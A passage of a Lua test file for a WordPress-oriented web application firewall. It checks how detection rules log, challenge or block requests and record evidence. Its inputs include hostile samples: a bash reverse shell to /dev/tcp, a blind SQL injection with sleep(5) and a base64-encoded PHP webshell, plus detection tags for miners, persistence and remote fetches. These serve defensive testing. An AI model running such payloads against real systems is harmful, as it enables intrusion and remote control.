  local PAST = " 426:WHOLE_IMAGEMAGICK_MVG;t=file;k=f;o=40020;past=1"
  ngx.now = function() return 1500 end -- one line of evidence a minute
  local h, seen = ask(PAST, c)
  check(h == "426 WAF_UPLOAD_CONTENT:WHOLE_IMAGEMAGICK_MVG_PAST logonly" and seen:find('value="o=40020 part=f"', 1, true), "426, past: " .. h .. " " .. seen)
  check(ask(" nr=426" .. PAST, c) == h, "426, not reported in the window, and a match past it")
  ngx.now = function() return 2000 end
  h, seen = ask(IN .. PAST, c)
  check(h == "426 WAF_UPLOAD_CONTENT:WHOLE_JSP_TAG logonly" and seen:find('value="ext=png"', 1, true), "426, in the window: " .. h .. " " .. seen)
  ngx.now = function() return 3000 end
  c.skip_rule_ids = { [426] = true }
  h, seen = ask(PAST, c)
  check(h == "" and seen == "", "426, excluded: no evidence")
  c.skip_rule_ids = nil
  check(ask(PAST .. at(402, "UPLOAD_PHP_TAG"), c) == "402 WAF_UPLOAD_CONTENT:UPLOAD_PHP_TAG block", "402 ends the check before it")
end

-- ── 418 to 420, on cfm_body's facts (the engine's call) ──────────────────────
do
  local engine = dofile("scripts/tests/waf_engine_stub.lua")
  set_only({ rule_body_facts_past = "block", rule_body_facts_disguise = "block", rule_body_facts_glued = "block" })
  local INSTALL = { uri = "/wp-admin/update.php", args = "action=upload-plugin" }
  local function facts(id, tag, more)
    engine.says({ { id, tag } })
    local c = upload(MP, "a=1")
    for k, v in pairs(more or {}) do c[k] = v end
    return (ask("", c, false))
  end
  for _, tag in ipairs({ "PAST_PHP_TAG_FILE", "PAST_WS_C99_FILE" }) do
    check(facts(418, tag) == "418 WAF_PHP_WEBSHELL_BODY:FACTS_" .. tag .. " block", "418: " .. facts(418, tag))
  end
  for _, tag in ipairs({ "PAST_PHP_TAG_FIELD", "PAST_EVAL_SG_FILE", "PAST_EVAL_SG_FIELD", "HIDDEN" }) do
    check(facts(418, tag) == "418 WAF_PHP_WEBSHELL_BODY:FACTS_" .. tag .. " logonly", "418 only logs " .. tag .. ": " .. facts(418, tag))
  end
  waf.set_rule("rule_body_facts_past", "challenge")
  check(facts(418, "PAST_PHP_TAG_FILE"):find(" challenge$") and facts(418, "HIDDEN"):find(" logonly$"), "418 at challenge")
  waf.set_rule("rule_body_facts_past", "disabled")
  check(facts(418, "PAST_PHP_TAG_FILE") == "" and facts(418, "HIDDEN") == "", "418 off: its tags that only log too")
  waf.set_rule("rule_body_facts_past", "challenge")
  check(facts(419, "DISGUISE") == "419 WAF_UPLOAD_CONTENT:FACTS_DISGUISE block", "419")
  check(facts(420, "GLUED") == "420 WAF_UPLOAD_CONTENT:FACTS_GLUED block", "420")
  check(facts(418, "PAST_PHP_TAG_FILE", INSTALL) == "" and facts(419, "DISGUISE", INSTALL) == "" and facts(420, "GLUED", INSTALL) ~= "", "an installer")
  for id, tag in pairs({ [418] = "PAST_PHP_TAG_FILE", [419] = "DISGUISE", [420] = "GLUED" }) do
    check(facts(id, tag, { body = "" }) == "" and facts(id, tag, { method = "PUT" }) == "", id .. ": a POST's body")
    waf.set_rule(MODES[id].name, "disabled")
    check(facts(id, tag) == "", id .. ": disabled")
  end
  engine.gone()
  waf._native_set_loaded(every)
end

-- ── Rules 427 and 428: an attack's words behind what the others read ─────────
do
  local shipped, logonly = require("cfm_waf_modes"), 0
  for _, id in ipairs({ 427, 428 }) do if shipped[id].mode == "logonly" and not shipped[id].hold then logonly = logonly + 1 end end
  check(logonly == 2, "427 and 428 ship logonly")
  local function on(more)
    local modes = { rule_padded_field = "logonly", rule_padded_body = "logonly" }
    for _, k in ipairs(more or {}) do modes[k] = "logonly" end
    set_only(modes)
  end
  -- the reasons of a POST of `line` behind done=1
  local function ask(line, more)
    local c = { uri = "/x", raw_uri = "/x", args = "", method = "POST", host = "t.example", ip = "192.0.2.1", cookie = "",
      body = "a=1", headers = { ["content-type"] = "application/x-www-form-urlencoded", ["content-length"] = "3" } }
    for k, v in pairs(more or {}) do c[k] = v end
    ngx.var.cfm_waf_hits = "v=1 set=" .. SET .. " done=1" .. line
    local _, _, _, action, hits = waf.check(c)
    local out = {}
    for _, h in ipairs(hits or {}) do out[#out + 1] = h.waf_rule_id .. " " .. h.reason .. " " .. h.action end
    return table.concat(out, "; "), action
  end
  local engine = dofile("scripts/tests/waf_engine_stub.lua")
  engine.finds({ { "/dev/tcp/", 322, "BASH_TCP" }, { "and sleep(5)", 309, "SQLI_LEXICAL" }, { "a=pd9wahag", 304, "B64_SUPERGLOBAL" } })
  on()
  local n = #logged
  check(ask(" 427:SQL;t=field;k=q;o=40020;past=1") == "427 WAF_PADDED:SQL_PAST logonly", "427, past the window")
  local ev = ""
  for i = n + 1, #logged do if logged[i]:find("evidence rule=427", 1, true) then ev = logged[i] end end
  check(ev:find('value="tag=SQL o=40020 part=q"', 1, true), "427: its evidence: " .. ev)
  check(ask(" 428:LOOKUP;t=raw;o=40020;past=1") == "428 WAF_PADDED:LOOKUP_PAST logonly", "428, past the window")
  for _, kind in ipairs({ "SHELL", "PERSIST", "FETCH", "MINER" }) do
    check(ask(" 427:" .. kind .. ";t=field;k=q;o=4000;past=0") == "427 WAF_PADDED:" .. kind .. " logonly", kind .. " in the window: nobody else reads past 2 KB")
  end
  for _, kind in ipairs({ "SQL", "LOOKUP", "READ" }) do
    check(ask(" 427:" .. kind .. ";t=field;k=q;o=4000;past=0") == "427 WAF_PADDED:" .. kind .. " logonly", kind .. " in the window: no rule that knows it has hit")
  end
  check(ask(" 427:SQL;t=field;k=q;o=4000;past=0 427:SHELL;t=field;k=q;o=40020;past=1") == "427 WAF_PADDED:SQL logonly", "the first of two")
  -- a rule of the first 2 KB that hits says it
  on({ "rule_reverse_shell" })
  local r = ask(" 427:SHELL;t=field;k=q;o=20;past=0", { args = "a=bash -i >& /dev/tcp/1.2.3.4/1" })
  check(r:find("^322 ") and not r:find("427"), "322 has hit: " .. r)
  r = ask(" 427:SHELL;t=field;k=q;o=20;past=0 427:MINER;t=field;k=q;o=40020;past=1", { args = "a=bash -i >& /dev/tcp/1.2.3.4/1" })
  check(r:find("^322 ") and r:find("427 WAF_PADDED:MINER_PAST", 1, true), "322 has hit, and past the window another word: " .. r)
  on({ "rule_sqli_blind_lexical" })
  r = ask(" 427:SQL;t=field;k=a;o=20;past=0", { body = "a=1) and sleep(5)" })
  check(r:find("^309 ") and not r:find("427"), "309 has hit: " .. r)
  r = ask(" 427:READ;t=field;k=a;o=20;past=0", { body = "a=1) and sleep(5)" })
  check(r:find("^309 ") and r:find("427 WAF_PADDED:READ", 1, true), "309 knows another word: " .. r)
  on()
  -- no answer is no hit
  check(ask("") == "" and ask(" nr=427,428") == "", "clean, not reported")
  local L = " 427:SQL;t=field;k=q;o=40020;past=1"
  check(ask(L, { skip_rule_ids = { [427] = true } }) == "", "excluded")
  check(ask(L, { critical_only = true }) == "", "critical_only")
  check(ask(L, { method = "PUT" }) == "", "a POST alone")
  waf.set_rule("rule_padded_field", "disabled")
  check(ask(L) == "", "disabled")
  waf.set_rule("rule_padded_field", "block")
  local _, action = ask(L)
  check(action == "block", "at block it blocks")
  -- 441 to 443: in base64
  for id, name in pairs({ [441] = "rule_b64_deep_field", [442] = "rule_b64_deep_body", [443] = "rule_b64_deep_file" }) do
    check(shipped[id].mode == "logonly", id .. " ships logonly")
    set_only({ [name] = "logonly" })
    check(ask(" " .. id .. ":DEEP2_PHP;t=field;k=q;o=40020;past=1") == id .. " WAF_B64_INJECT:DEEP2_PHP_PAST logonly", id .. " past the window")
    check(ask(" " .. id .. ":DEEP_SHELL;t=field;k=q;o=200;past=0") == id .. " WAF_B64_INJECT:DEEP_SHELL logonly", id .. " in it")
    set_only({ [name] = "logonly", rule_b64_injection = "logonly" })
    local b = "a=PD9waHAgc3lzdGVtKCRfR0VUWzFdKTs/Pg=="
    r = ask(" " .. id .. ":DEEP_PHP;t=field;k=q;o=20;past=0", { body = b })
    check(r:find("^304 ") and not r:find(tostring(id), 1, true), id .. " where 304 has hit: " .. r)
    r = ask(" " .. id .. ":DEEP_PHP;t=field;k=q;o=20;past=0", { body = "a=1" })
    check(r == id .. " WAF_B64_INJECT:DEEP_PHP logonly", id .. " where it has not: " .. r)
  end
  -- whose word each is: a hit of any of these silences it, one of another rule does not
  local OWN = { SQL = { 301, 309, 319 }, LOOKUP = { 328 }, READ = { 305, 307, 701 }, SHELL = { 322, 323, 324, 325, 327 },
                PERSIST = { 322, 323, 324, 325, 327 }, FETCH = { 322, 323, 324, 325, 327 }, MINER = { 322, 323, 324, 325, 327 } }
  local TAG = { [301] = "SQLI", [304] = "B64_EXEC", [305] = "WRAP_PHP", [307] = "XXE_SYSTEM", [309] = "SQLI_LEXICAL", [319] = "SQLI_UNION_VARIANT",
                [322] = "BASH_TCP", [323] = "CRONTAB_EDIT", [324] = "INSMOD_TMP", [325] = "CERTUTIL_URLCACHE", [327] = "XMRIG_O",
                [328] = "JNDI", [338] = "NESTED_SHELL_FETCH_TO_EXEC", [701] = "SSRF_GOPHER" }
  local modes, all = require("cfm_waf_modes"), {}
  for id in pairs(TAG) do all[#all + 1] = modes[id].name end
  for kind, own in pairs(OWN) do
    local mine = {}
    for _, id in ipairs(own) do mine[id] = true end
    for id, tag in pairs(TAG) do
      engine.says({ { id, tag } })
      for _, padded in ipairs({ 427, 428 }) do
        on(all)
        r = ask(" " .. padded .. ":" .. kind .. ";t=field;k=q;o=20;past=0")
        check(r:find(id .. " ", 1, true) and (r:find(padded .. " WAF_PADDED", 1, true) == nil) == (mine[id] == true), padded .. " " .. kind .. " beside " .. id .. ": " .. r)
        waf.set_rule(modes[id].name, "disabled")
        check(ask(" " .. padded .. ":" .. kind .. ";t=field;k=q;o=20;past=0") == padded .. " WAF_PADDED:" .. kind .. " logonly", padded .. " " .. kind .. ", " .. id .. " off")
      end
    end
  end
  for _, id in ipairs({ 304, 338 }) do
    engine.says({ { id, TAG[id] } })
    set_only({ rule_b64_deep_field = "logonly", [modes[id].name] = "logonly" })
    r = ask(" 441:DEEP_PHP;t=field;k=q;o=20;past=0")
    check(r:find("^" .. id) and not r:find("441", 1, true), "441 where " .. id .. " has hit: " .. r)
  end
  engine.gone()
  waf._native_set_loaded(every)
end

-- ── Rule 444: what 431, 434 and 436 to 439 look for, further than they read ───
do
  check(MODES[444].mode == "logonly" and not MODES[444].hold, "444 ships logonly")
  local OWN = { B64_PHP_OPENER = 438, JS_HEX_OPENER = 437, CHAR_POOL_BUILDER = 431, DECODE_CHAIN = 436, NUMERIC_XOR_OBFUSCATION = 439,
                FORM_SG_CALL = 434, FORM_CHAR_POOL = 431, FORM_DECODE_CHAIN = 436, FORM_JS_HEX_OPENER = 437,
                SG_GET_CALL = 434, SG_POST_CALL = 434, SG_REQUEST_CALL = 434, SG_COOKIE_CALL = 434, SG_SERVER_HTTP_CALL = 434 }
  local shipped = {}
  for _, id in ipairs({ 431, 434, 436, 437, 438, 439, 444, 402, 427 }) do shipped[MODES[id].name] = MODES[id].mode end
  local JSON = "application/json"
  local function c(more) local q = upload(JSON, "a=1"); q.uri, q.raw_uri = "/x", "/x"; for k, v in pairs(more or {}) do q[k] = v end return q end
  local n = 0
  for tag, own in pairs(OWN) do
    n = n + 1
    local L, want = at(444, tag), "444 WAF_PHP_HIDDEN:" .. tag .. " logonly"
    set_only(shipped)
    local seen = #logged
    check(ask(L, c()) == want, tag .. ": " .. ask(L, c()))
    ask(L, c({ ip = "192.0.2." .. n }))
    check(table.concat(logged, "\n", seen + 1):find('evidence rule=444 [^\n]*value="for=' .. own .. " tag=" .. tag .. ' len=3"'), tag .. ": its evidence")
    -- the rule itself has hit: it has said so, and acted
    check(not ask(at(own, (tag:gsub("^FORM_", ""))) .. L, c()):find("444", 1, true), tag .. " in the first 2 KB")
    -- one that matched there and was let go says nothing: the shape further down is told
    local other = own == 436 and 431 or 436
    check(ask(at(other, "X") .. L, c({ skip_rule_ids = { [other] = true } })) == want, tag .. " where " .. other .. " has hit and is excluded")
    -- where the rule does not look, or not here
    seen = #logged
    check(ask(L, c({ skip_rule_ids = { [own] = true } })) == "", tag .. ": an exclude of " .. own)
    check(ask(L, c({ ip = "192.0.2." .. 40 + n, skip_rule_ids = { [444] = true } })) == "", tag .. ": an exclude of 444")
    check(ask(L, c({ ip = "192.0.2." .. 60 + n, critical_only = true })) == "", tag .. ": the site's owner switched the WAF off")
    check(ask(L, c({ method = "PUT" })) == "" and ask(L, c({ body = "" })) == "", tag .. ": a POST with a body alone")
    check(not table.concat(logged, "\n", seen + 1):find("evidence rule=444", 1, true), tag .. ": no evidence of what is no hit")
    local opener = own == 437 or own == 438
    for uri, on in pairs({ ["/wp-admin/admin.php"] = not opener, ["/wp-admin/admin-ajax.php"] = own ~= 437,
                           ["/wp-admin/admin-post.php"] = own ~= 437, ["/wp-admin/update.php"] = false }) do
      local q = c({ uri = uri, raw_uri = uri, args = uri:find("update", 1, true) and "action=upload-plugin" or "" })
      check(ask(L, q) == (on and want or ""), tag .. " on " .. uri .. ": " .. ask(L, q))
    end
    -- never ahead of what acts, and nothing where a rule has blocked
    check(not ask(at(402, "UPLOAD_PHP_TAG") .. L, c()):find("444", 1, true), tag .. " behind a block")
    local q = c({ ip = "192.0.2." .. 20 + n })
    ngx.var.cfm_waf_hits = NONE .. at(405, "OBFUSCATED_0000") .. L
    waf.set_rule("rule_script_obfuscation", "challenge_v2")
    local _, reason, ttl, action, hits = waf.check(q)
    check(action == "challenge_v2" and reason:find("^WAF_SCRIPT_OBFUSCATION") and #hits == 2 and hits[2].waf_rule_id == 444
      and hits[2].ttl == waf.get_config().default_ttl_sec, tag .. " beside a challenge: " .. tostring(reason) .. " " .. tostring(ttl))
    waf.set_rule("rule_script_obfuscation", "disabled")
    check(ask(at(427, "SQL") .. L, c()) == "427 WAF_PADDED:SQL logonly; " .. want, tag .. " beside 427: " .. ask(at(427, "SQL") .. L, c()))
    waf.set_rule(MODES[own].name, "disabled")
    check(ask(L, c()) == "", tag .. ": " .. own .. " is switched off")
    waf.set_rule(MODES[own].name, MODES[own].mode)
    waf.set_rule("rule_php_hidden_deep", "disabled")
    check(ask(L, c()) == "", tag .. ": 444 is switched off")
  end
  check(n == 14, "its tags")
  set_only(shipped)
  local admin = c({ uri = "/wp-admin/admin.php", raw_uri = "/wp-admin/admin.php" })
  check(ask(at(438, "B64_PHP_OPENER") .. at(444, "DECODE_CHAIN"), admin) == "444 WAF_PHP_HIDDEN:DECODE_CHAIN logonly", "behind an opener that /wp-admin/ may send")
  check(ask(" nr=444", c()) == "" and ask(at(444, "DECODE_CHAIN", nil, true), c()) == "", "not reported, or past the first 32 KB")
end

-- ── Rule 614: a rule that acts could not be asked about the body ─────────────
do
  local shipped = require("cfm_waf_modes")
  check(shipped[614].mode == "challenge_v2" and not shipped[614].hold, "614 ships at challenge_v2")
  local minute = 900
  local function ask(line, more)
    local c = { uri = "/x", raw_uri = "/x", args = "", method = "POST", host = "t.example", ip = "192.0.2.1", cookie = "",
      body = "a=1", headers = { ["content-type"] = "application/x-www-form-urlencoded", ["content-length"] = "3" } }
    for k, v in pairs(more or {}) do c[k] = v end
    minute = minute + 1
    ngx.now = function() return minute * 300 end
    ngx.var.cfm_waf_hits = "v=1 set=" .. SET .. " done=1" .. line
    local _, reason, _, action, hits = waf.check(c)
    local out = {}
    for _, h in ipairs(hits or {}) do out[#out + 1] = h.waf_rule_id .. " " .. h.reason .. " " .. h.action end
    return table.concat(out, "; "), action, reason
  end
  local function on(modes)
    modes.rule_unanswered = modes.rule_unanswered or "challenge_v2"
    modes.rule_body_facts_glued = modes.rule_body_facts_glued or "block" -- off, it takes BODY with it
    set_only(modes)
  end
  local function body_of(ids, n) return " nr=" .. ids:gsub("%.", ",") .. " 614:BODY;t=rules;k=" .. ids .. ";o=" .. n .. ";past=0" end
  local BODY = body_of("402.434", 2)
  local SAID = "614 WAF_UNREAD:BODY challenge_v2"
  on({ rule_upload_content = "block" })
  local n = #logged
  check(ask(BODY) == SAID, "614: " .. ask(BODY))
  local seen
  for i = n + 1, #logged do if logged[i]:find("evidence rule=614", 1, true) then seen = logged[i] end end
  check(seen and seen:find("tag=BODY rules=402,434", 1, true), "614's evidence: " .. tostring(seen))
  check(ask(" nr=402") == "" and ask("") == "", "not for the sender's doing, or nothing")
  check(ask(" nr=402,434 614:BODY;t=rules;k=434;o=1;past=0") == "", "402 for what is ours, and 434 is off")
  check(ask(" nr=402,434 614:BODY;t=rules;k=434;o=2;past=0") == SAID, "more rules than are named: any that was not reported")
  check(ask(BODY, { body = "" }) == "", "no body read: its line is not this check's")
  -- the rules that were not asked do nothing here
  on({ rule_upload_content = "logonly" })
  check(ask(BODY) == "", "the rules log only on this node")
  on({ rule_php_superglobal_callable = "challenge_v2" })
  check(ask(BODY) == SAID, "one of the two acts")
  on({ rule_upload_content = "block" })
  check(ask(BODY, { skip_rule_ids = { [402] = true } }) == "", "the one that acts is excluded")
  check(ask(BODY, { skip_rule_ids = { [434] = true } }) == SAID, "the other one is")
  n = #logged
  check(ask(BODY, { skip_rule_ids = { [614] = true } }) == "", "614 itself is")
  -- the site's owner switched the WAF off: the rules that stay on count, and no other
  check(ask(BODY, { critical_only = true }) == "", "critical_only")
  for i = n + 1, #logged do check(not logged[i]:find("evidence rule=614", 1, true), "evidence of no hit: " .. logged[i]) end
  on({ rule_upload_content = "block" })
  waf.set_rule(shipped[10001].name, "block")
  check(ask(body_of("402.10001", 2), { critical_only = true }) == SAID, "critical_only, a CVE's rule")
  on({ rule_upload_content = "block" })
  -- a body that the vhost, or the node, takes as it is
  waf._evidence_reset()
  n = #logged
  check(ask(BODY, { skip_rule_ids = { [420] = true } }) == "", "420 is excluded")
  seen = nil
  for i = n + 1, #logged do if logged[i]:find("evidence rule=614", 1, true) then seen = logged[i] end end
  check(seen and seen:find("tag=BODY rules=402,434 let_go=420", 1, true), "and the log says what nobody looked for: " .. tostring(seen))
  check(ask(BODY:gsub("BODY", "BUDGET"), { skip_rule_ids = { [420] = true } }) == "614 WAF_UNREAD:BUDGET challenge_v2", "and says nothing of the budget")
  on({ rule_upload_content = "block", rule_body_facts_glued = "disabled" })
  check(ask(BODY) == "", "420 is off on this node")
  on({ rule_upload_content = "block" })
  -- a plugin's upload: 402 stands down there
  local INSTALL = { uri = "/wp-admin/update.php", raw_uri = "/wp-admin/update.php?action=upload-plugin", args = "action=upload-plugin" }
  check(ask(BODY, INSTALL) == "", "402 stands down on an installer")
  on({ rule_php_file_body = "block" })
  check(ask(body_of("402.416", 2), INSTALL) == SAID, "416 does not")
  -- a rule that ships at logonly and blocks on this node
  on({ rule_upload_content_whole = "block" })
  check(ask(body_of("426", 1)) == SAID, "426 blocks on this node")
  on({ rule_upload_content = "block" })
  -- a rule at logonly with a tag that blocks
  on({ rule_probe_marker = cfg.rule_probe_marker })
  waf.set_rule("rule_probe_marker", shipped[335].mode)
  check(ask(body_of("335", 1)) == SAID, "a tag of it blocks")
  -- its own switches
  on({ rule_upload_content = "block", rule_unanswered = "disabled" })
  check(ask(BODY) == "", "disabled")
  on({ rule_upload_content = "block", rule_unanswered = "logonly" })
  check(ask(BODY) == "614 WAF_UNREAD:BODY logonly", "logonly")
  on({ rule_upload_content = "block", rule_unanswered = "block" })
  local out, action = ask(BODY)
  check(out == "614 WAF_UNREAD:BODY block" and action == "block", "at block it blocks: " .. out)
  on({ rule_upload_content = "block" })
  -- behind any other hit, a challenge of a high-risk family first of all: a cleared client is
  -- judged by the headline, and 614's says little
  local engine = dofile("scripts/tests/waf_engine_stub.lua")
  engine.finds({ { "/dev/tcp/", 322, "BASH_TCP" } })
  on({ rule_upload_content = "block", rule_webshell_ping = "challenge_v2", rule_reverse_shell = "challenge_v2" })
  local all, act, reason = ask(BODY, { args = "a=bash -i >& /dev/tcp/1.2.3.4/1" })
  check(all:find("614 ", 1, true) and act == "challenge_v2" and reason:find("^WAF_RCE"), "the headline: " .. tostring(reason) .. " of " .. all)
  -- a node may have set that one to a lesser tier
  on({ rule_upload_content = "block", rule_reverse_shell = "challenge", rule_unanswered = "challenge_click" })
  all, act, reason = ask(BODY, { args = "a=bash -i >& /dev/tcp/1.2.3.4/1" })
  check(all:find("614 ", 1, true) and act == "challenge" and reason:find("^WAF_RCE"), "still its headline: " .. tostring(reason) .. " of " .. all)
  on({ rule_upload_content = "block", rule_reverse_shell = "challenge", rule_unanswered = "block" })
  all, act, reason = ask(BODY, { args = "a=bash -i >& /dev/tcp/1.2.3.4/1" })
  check(act == "block" and reason == "WAF_UNREAD:BODY", "a block is a block: " .. tostring(reason))
  engine.gone()
  check(waf.post_clearance_action("challenge_v2", "WAF_UNREAD:BODY", "logonly", "block") == "logonly", "once the challenge is solved it is logged")
end

-- ── No answer, for a reason of ours: counted, said once a minute ─────────────
do
  local v, was = {}, ngx.shared
  local hour, ttl = 5000, {}
  ngx.shared = { cfm_metrics = {
    incr = function(_, k, by) if not v[k] then return nil, "not found" end v[k] = v[k] + by return v[k] end,
    add = function(_, k, x, t) if v[k] then return false, "exists" end v[k], ttl[k] = x, t return true end,
    get = function(_, k) return v[k] end } }
  ngx.now = function() return hour * 3600 end
  waf._native_set_loaded(function(set) return (set == nil or set == SET) and 1 or 0 end, function() return 18 end)
  local function ask(line, more)
    local c = { uri = "/x", raw_uri = "/x", args = "", method = "POST", host = "t.example", ip = "192.0.2.1", cookie = "",
      body = "a=1", headers = { ["content-type"] = "application/x-www-form-urlencoded", ["content-length"] = "3" } }
    for k, x in pairs(more or {}) do c[k] = x end
    ngx.var.cfm_waf_hits = line
    waf.check(c)
    return (waf.native_state(SET, "416") or ""):match("waf_silent=(%S+)")
  end
  set_only({ rule_php_file_body = "block" })
  local n = #logged
  check(ask(NONE) == "-" and ask(NONE .. " nr=402 614:BODY;t=rules;k=402;o=1;past=0") == "-", "an answer, and 614's")
  check(ask(NONE .. " nr=402,403,404 614:BODY;t=rules;k=402;o=3;past=0") == "-", "more than 614 names")
  check(ask(nil, { method = "GET", body = "" }) == "-", "no body")
  check(ask(nil) == "body:1" and ask("garbage") == "body:2", "a body it says nothing of")
  check(ask(NONE .. " nr=402,434 614:BODY;t=rules;k=434;o=1;past=0") == "body:2,rules:1", "402 is ours")
  local said = {}
  for i = n + 1, #logged do if logged[i]:find("kind=waf_no_answer", 1, true) then said[#said + 1] = logged[i] end end
  check(#said == 2 and said[1]:find("what=body why=no_line host=t.example uri=/x", 1, true)
    and said[2]:find("what=rules why=nr=402 ", 1, true), "one line a minute and kind: " .. table.concat(said, " / "))
  check(ttl["wafsilent_log|body"] == 60 and ttl["wafsilent|body|" .. hour] == 7200, "kept a minute, and two hours")
  hour = hour + 1
  check(ask(nil) == "body:3,rules:1", "this hour and the last one")
  hour = hour + 2
  check(ask(NONE) == "-", "no older one")
  -- before version 18 there is no 614: what the request brought about looks the same
  waf._native_set_loaded(function(_, _, id) return id == 614 and 0 or 1 end, function() return 17 end)
  check(ask(NONE .. " nr=402") == "-", "an engine without 614")
  waf._native_set_loaded(function(set) return (set == nil or set == SET) and 1 or 0 end, function() return 18 end)
  check(ask(NONE .. " nr=99999") == "-", "no rule of ours")
  check(ask(NONE .. " nr=402,99999") == "rules:1" and ask(nil) == "body:1,rules:1", "one of ours beside it")
  hour = hour + 2
  -- a worker without an engine: the check says that, not this
  waf._native_set_loaded(function() return 0 end, function() return 18 end)
  check(ask(nil) == "-", "no rule loaded")
  waf._native_set_loaded(nil)
  ask(nil)
  check(v["wafsilent|body|" .. hour] == nil, "no engine")
  waf._native_set_loaded(function(set) return set == SET and 1 or 0 end)
  ngx.shared = was
end

-- ── native_state: this worker's rules for /__ssl_debug ──────────────────────
do
  local v1 = function() return 1 end
  -- the FFI takes an unsigned int: a longer id never reaches it
  waf._native_set_loaded(function(s, n, id)
    assert(id < 2 ^ 32, "an id past unsigned int")
    return yes(s, n, id)
  end, v1)
  check(waf.native_state(SET, "4294967296") == "waf=ok\nwaf_engine=1\nwaf_loaded=", "an id past 9 digits")
  waf._native_set_loaded(yes, v1)
  check(waf.native_state(SET, "416,402") == "waf=ok\nwaf_engine=1\nwaf_loaded=416", "the loaded ids")
  check(waf.native_state("ffffffffffff", "416") == "waf=ok\nwaf_engine=1\nwaf_loaded=", "another set: none")
  waf._native_set_loaded(nil)
  check(waf.native_state(SET, "416") == "waf=none", "no engine")
  waf._native_set_loaded(yes)
  check(waf.native_state(SET, "416") == "waf=none", "no version symbol")
  waf._native_set_loaded(yes, v1)
  for _, q in ipairs({ { nil, nil }, { SET, nil }, { "zz", "416" }, { SET .. "0", "416" }, { SET, "" },
                       { SET, "416;x" }, { SET, ("1,"):rep(2100) } }) do
    check(waf.native_state(q[1], q[2]) == nil, "not asked: " .. tostring(q[1]) .. " " .. tostring(q[2]):sub(1, 20))
  end
  check(waf.native_state(SET, "99999999999999999999") == "waf=ok\nwaf_engine=1\nwaf_loaded=", "an id out of range")
end

-- ── The operator's file: an old native_source changes nothing, and says so ───
do
  local function load(over)
    local keep = package.loaded["cfm_waf"]
    package.loaded["cfm_waf"], package.loaded["cfm_waf_config"] = nil, over
    local n = #logged
    local c = require("cfm_waf").get_config()
    package.loaded["cfm_waf"], package.loaded["cfm_waf_config"] = keep, nil
    return c, n
  end
  for _, v in ipairs({ "lua", { [501] = "lua", [402] = "shadow" } }) do
    local c, n = load({ native_source = v, rule_auth_burst = "logonly" })
    check(c.native_source == nil and c.rule_auth_burst == "logonly", "native_source is no key, the others apply")
    check(#logged == n + 1 and logged[#logged]:find("native_source ignored", 1, true), "one line: " .. tostring(logged[#logged]))
  end
  local c, n = load({ block_ttl_sec = 5 })
  check(c.block_ttl_sec == 5 and #logged == n, "nothing to say of any other")
  require("cfm_waf_util").init(cfg)
  require("cfm_waf_detectors").init(cfg, require("cfm_waf_util"))
  -- how much of a body cfm.lua reads, as the engine is told
  check(require("cfm_waf_detectors").BODY_CUT == 32768, "the body the edge reads")
  -- and how far the rules read is no key of cfm_waf_config.lua
  for k in pairs(cfg) do
    check(k == "max_scan_len" or k == "bad_ua_min_score" or not (k:find("scan_len$") or k:find("min_score$")), k .. ": whose limit?")
  end
end

if fails > 0 then
  io.stderr:write(fails .. " failure(s)\n")
  os.exit(1)
end
print("cfm_waf_native_test: ok")
